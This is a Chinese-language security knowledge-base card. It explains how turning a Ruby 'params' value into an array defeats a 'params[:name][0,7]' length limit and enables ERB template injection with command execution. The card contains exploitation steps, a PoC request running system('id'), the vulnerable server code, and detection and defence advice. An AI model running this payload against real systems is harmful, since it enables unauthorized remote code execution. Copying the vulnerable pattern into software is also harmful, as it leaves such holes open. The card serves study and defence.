---
id: web-generic-ssti-ruby-params-array-slice-length-bypass-erb
title: Ruby 参数数组类型混淆绕过 ERB 注入长度限制：params[:name][0,7] 对数组按元素切片而非按字符
type: scenario
domain: web
path: web/generic/ssti
technique: ruby-params-array-slice-length-bypass-erb-ssti
tags:
- ruby
- ssti
- erb
- type-confusion
- array
- rce
- rack
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1248
  verified_at: '2026-12-14T12:33:44+08:00'
  notes: 已对照原文核对：params[:name][0,7] 对数组按元素切片（Array#[] 返回前7个元素）、插值 to_s 成 ["<%=...%>", ...] 拼入 ERB 源码、do 参数按同样插值构造使比较成立、<%=system(...)%> 元素直接执行，与原文非预期 exp 一致；已修正 Rack 重复键语义表述（普通重复键取最后一值，需[]语法才数组化）。未验证点：PoC 未复跑；原文无组件版本（Ruby/Rack 环境），未 set-versions。
url: /docs/web/generic/ssti/web-generic-ssti-ruby-params-array-slice-length-bypass-erb/
draft: false
kb_aliases:
- Ruby 数组切片绕过
- params 数组类型混淆
- '[0,7] 数组切片'
- ERB 长度限制绕过
- Ruby 弱类型参数
- Array#[] 元素切片
---

## 一句话结论

应用用 `params[:name][0,7]` 截取“前 7 个字符”来限制 ERB 模板注入的载荷长度时，若通过 URL 传 `name[]=...` 把参数变成数组，Ruby 的 `Array#[](0,7)` 返回的是前 7 个**元素**而非 7 个字符；字符串插值 `"#{arr}"` 会把数组 `to_s` 成 `["<载荷>", ...]` 拼进 ERB 模板，攻击者让单个元素承载完整 ERB 表达式（如 `<%= system('id') %>`），即可绕过长度限制，在 `ERB.new(...).result` 渲染时执行命令。

## 原理

- **Rack/Sinatra 参数数组化**：请求 `?name[]=a&name[]=b` 时 `params[:name]` 为 Array（普通重复键 `name=a&name=b` 在 Rack 中取最后一个值，需 `[]` 语法才会数组化）。
- **切片语义差异**：`"abcdefgh"[0,7]` 取前 7 个字符；`["p1","p2","p3"][0,7]` 取前 7 个**元素**。每个元素长度不受 7 限制，长度限制因此失效。
- **插值语义**：Ruby 字符串插值 `"#{array}"` 调用 `to_s`，Ruby 1.9+ 的 `Array#to_s` 等价 `inspect`，输出形如 `["<%= system('id') %>", "1", ...]`。该文本被拼进 ERB 模板源码，`<%= %>` 片段保留下来交给 ERB 编译执行。
- **守卫比较同样插值**：`params[:do] == "#{params[:name][0,7]} is working"` 右侧同样把数组 `to_s` 后拼串；攻击者把 `do` 设为与插值结果一致的字符串（含引号、逗号）即可让比较成立，进入渲染分支。
- **为什么能 RCE**：ERB 无沙箱，`<%= system('...') %>` 在服务端执行 Ruby 代码；载荷放在数组元素中，`[0,7]` 只限制元素个数，不限制元素长度与内容。

## 触发条件

- Ruby Web 应用（Sinatra/Rails 等）把 `params[:x]` 直接做 `[0,n]` 切片并当作字符串使用，用于长度限制或截断。
- 截断结果进入 `ERB.new(template).result` 等模板源码位置（而非模板变量值），且未做 HTML/模板转义。
- 参数可被 `[]` 语法数组化，且应用未校验 `is_a?(String)`。
- 命令输出可回显，或可用外带通道（DNS/HTTP）确认执行。

## 利用步骤

1. 探测数组化：`?name[]=a&name[]=b` 观察行为是否异常（如报错、逻辑分支变化），确认 `params[:name]` 可为数组。
2. 构造每个元素为完整 ERB 表达式，如 `name[]=<%=system('id')%>`，其余元素填 `1..6`（凑够 7 个元素以内）。
3. 计算 `"#{params[:name][0,7]} is working"` 的插值结果（形如 `["<%=system('id')%>", "1", ...] is working`），把同样内容作为 `do` 参数（URL 编码后）提交，使比较成立。
4. 请求触发 `ERB.new(...).result`，模板中的 `<%= %>` 执行，命令输出随响应回显；无回显时改用 `ping`/`curl` 外带。

## PoC

```text
GET /work?do=%5B%22%3C%25%3Dsystem('id')%25%3E%22%2C%20%221%22%5D%20is%20working&name%5B%5D=%3C%25%3Dsystem('id')%25%3E&name%5B%5D=1 HTTP/1.1
Host: target
```

解码后关键参数：

```text
do=["<%=system('id')%>", "1"] is working
name[]=<%=system('id')%>
name[]=1
```

服务端等价逻辑：

```ruby
if params[:do] == "#{params[:name][0,7]} is working"
  ERB.new("<script>alert('#{params[:name][0,7]} working successfully!')</script>").result
end
```

## 变体与关联

- 无长度限制的普通 ERB 注入见 [[web-generic-ssti-ruby-erb-percent-x-command-exec]]；本卡重点是数组切片绕过长度限制。
- 同类“数组/字符串语义重复”类型混淆：JavaScript 中 `for...of` 对数组迭代元素、对字符串迭代字符，可绕过逐字符过滤（见 Express 查询参数类型混淆卡）；PHP 中数组传入 `strpos`/`ereg` 返回非预期值。
- 变体：`[0..6]`、`first(7)`、`take(7)` 对数组同样按元素；若代码先 `.to_s[0,7]` 或显式 `String(params[:name])` 则绕过失效；元素内也可用 `<% %>` 执行不输出表达式、或 `%x{}`。
- 边界：ERB 被转义/沙箱、模板变量化（`ERB.new(tpl).result(binding)` 但用户值只作变量）、参数被强制字符串化时，本路径不成立。

## 检测与防御

- 检测：请求中出现 `name[]=` 等数组化参数且值含 `<%`、`<%=`、`%x{` 等 ERB 标记；`do` 参数出现数组 `to_s` 形态（`["...", ...]`）；ERB 渲染异常或响应中出现命令输出。
- 防御：参数使用前做类型校验（`params[:name].is_a?(String)`，否则拒绝）；需要截断时先 `to_s` 再按字符切片；不要把用户输入作为模板源码交给 ERB；必须动态模板时使用沙箱/白名单；关闭错误回显。
